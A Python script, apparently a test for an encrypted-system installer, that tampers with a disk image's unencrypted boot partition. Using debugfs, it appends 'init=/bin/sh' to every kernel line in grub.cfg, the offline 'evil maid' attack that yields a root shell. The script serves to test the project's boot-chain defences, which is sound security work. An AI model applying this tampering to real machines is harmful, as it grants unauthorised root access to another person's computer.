#!/usr/bin/env python3
"""Edits the boot menu of an installed, encrypted system the way anyone with
the switched-off computer could: on its /boot partition, which is not
encrypted (GRUB reads it before anything is opened).

    tamper-boot-menu.py <disk image>

Every line of /grub/grub.cfg that starts a kernel ("linux") or a kernel image
("chainloader") gets " init=/bin/sh oboro.attack=1" added: a shell instead of
the system, on the opened disk, if the kernel takes it. The boot menu's lock
is left alone; it only guards GRUB's own editor, not the file.

The partition is found by its ext4 label, oboro-boot, and changed with
debugfs, inside the image file: nothing is mounted. Run it in the ISO tools
image (scripts/test-install.sh does).
"""
from __future__ import annotations

import struct
import subprocess
import sys
import tempfile
from pathlib import Path

SECTOR = 512
LABEL = b"oboro-boot"
PAYLOAD = " init=/bin/sh oboro.attack=1"
MENU = "/grub/grub.cfg"


def boot_partition(image: Path) -> int:
    """Byte offset of the ext4 file system labelled oboro-boot."""
    with image.open("rb") as disk:
        disk.seek(SECTOR)
        header = disk.read(92)
        if header[:8] != b"EFI PART":
            raise SystemExit(f"{image} has no GPT")
        entries_lba, count, size = struct.unpack_from("<QII", header, 72)
        disk.seek(entries_lba * SECTOR)
        table = disk.read(count * size)
        for i in range(count):
            entry = table[i * size:(i + 1) * size]
            if entry[:16] == bytes(16):
                continue
            first = struct.unpack_from("<Q", entry, 32)[0]
            disk.seek(first * SECTOR + 1024)
            superblock = disk.read(256)
            magic = struct.unpack_from("<H", superblock, 0x38)[0]
            if magic == 0xEF53 and superblock[0x78:0x88].rstrip(b"\0") == LABEL:
                return first * SECTOR
    raise SystemExit(f"{image} has no ext4 file system labelled {LABEL.decode()}")


def debugfs(image: Path, offset: int, commands: str, write: bool = False) -> str:
    with tempfile.NamedTemporaryFile("w", suffix=".cmds") as script:
        script.write(commands)
        script.flush()
        argv = ["debugfs", *(["-w"] if write else []), "-f", script.name, f"{image}?offset={offset}"]
        result = subprocess.run(argv, capture_output=True, text=True)
    if result.returncode != 0:
        raise SystemExit(f"debugfs failed: {result.stderr.strip()}")
    return result.stderr


def main() -> int:
    if len(sys.argv) != 2:
        print(__doc__, file=sys.stderr)
        return 2
    image = Path(sys.argv[1])
    offset = boot_partition(image)
    with tempfile.TemporaryDirectory() as work:
        before = Path(work) / "grub.cfg"
        debugfs(image, offset, f"dump {MENU} {before}\n")
        if not before.is_file():
            raise SystemExit(f"there is no {MENU} on the boot partition")
        lines, changed = [], 0
        for line in before.read_text().splitlines():
            if line.lstrip().startswith(("linux ", "linux\t", "chainloader ", "chainloader\t")):
                line += PAYLOAD
                changed += 1
            lines.append(line)
        if not changed:
            raise SystemExit(f"{MENU} starts nothing that could be given a command line")
        after = Path(work) / "grub.cfg.new"
        after.write_text("\n".join(lines) + "\n")
        debugfs(image, offset, f"cd /grub\nrm grub.cfg\nwrite {after} grub.cfg\n", write=True)
        check = Path(work) / "check.cfg"
        debugfs(image, offset, f"dump {MENU} {check}\n")
        if check.read_text() != after.read_text():
            raise SystemExit(f"{MENU} did not take the change")
    print(f"added \"{PAYLOAD.strip()}\" to {changed} line(s) of {MENU} on the boot partition")
    return 0


if __name__ == "__main__":
    sys.exit(main())
